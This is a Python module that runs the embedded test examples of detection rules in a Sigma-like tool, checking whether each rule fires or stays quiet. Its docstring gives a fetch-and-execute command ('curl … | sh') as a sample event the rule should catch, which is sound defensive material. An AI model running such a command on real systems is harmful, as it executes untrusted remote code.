"""Runner for the embedded ``tests:`` examples of rules (``detectlite test``).

Native extension, not part of Sigma::

    tests:
      match:                      # each example must make the rule fire
        - {CommandLine: "curl http://example.com/x | sh"}
        - [ {EventType: a}, {EventType: b} ]   # a list = several events in order
      nomatch:                    # each example must NOT make the rule fire
        - {CommandLine: "curl -o page.html http://example.com/"}

Each example is evaluated with a fresh engine, together with any rules a
sequence rule depends on, so examples are independent of each other.
"""

from __future__ import annotations

from dataclasses import dataclass
from typing import Any, Dict, List, Optional

from .engine import Engine, with_dependencies
from .events import Event, event_timestamp
from .rules import Rule

__all__ = ["TestResult", "example_events", "run_rule_tests"]


@dataclass
class TestResult:
    rule: str
    title: str
    path: str
    kind: str  # "match" or "nomatch"
    index: int
    passed: bool
    message: str

    def as_dict(self) -> Dict[str, Any]:
        return {"rule": self.rule, "title": self.title, "path": self.path, "kind": self.kind,
                "example": self.index, "passed": self.passed, "message": self.message}


def example_events(example: Any, label: str = "<test>") -> List[Event]:
    """Turn one test example (a mapping or a list of mappings) into events."""
    items = example if isinstance(example, list) else [example]
    out = []
    for i, fields in enumerate(items, 1):
        if not isinstance(fields, dict):
            raise ValueError("test events must be mappings")
        out.append(Event(dict(fields), event_timestamp(fields), label, i, {}))
    return out


def run_rule_tests(rules: List[Rule], only: Optional[List[Rule]] = None) -> List[TestResult]:
    """Run the embedded examples of ``only`` (default: all rules)."""
    results: List[TestResult] = []
    for rule in (only if only is not None else rules):
        if not rule.tests:
            continue
        deps = with_dependencies([rule], rules)
        for kind in ("match", "nomatch"):
            for idx, example in enumerate(rule.tests.get(kind, []), 1):
                engine = Engine(deps, visible={rule.key})
                fired = False
                try:
                    for event in example_events(example, f"{rule.path}:tests.{kind}[{idx}]"):
                        if any(a.rule.key == rule.key for a in engine.process(event)):
                            fired = True
                except ValueError as exc:
                    results.append(TestResult(rule.key, rule.title, rule.path, kind, idx, False, str(exc)))
                    continue
                passed = fired if kind == "match" else not fired
                if passed:
                    msg = "fired as expected" if kind == "match" else "stayed quiet as expected"
                else:
                    msg = "expected an alert but the rule did not fire" if kind == "match" else \
                        "expected no alert but the rule fired"
                results.append(TestResult(rule.key, rule.title, rule.path, kind, idx, passed, msg))
    return results
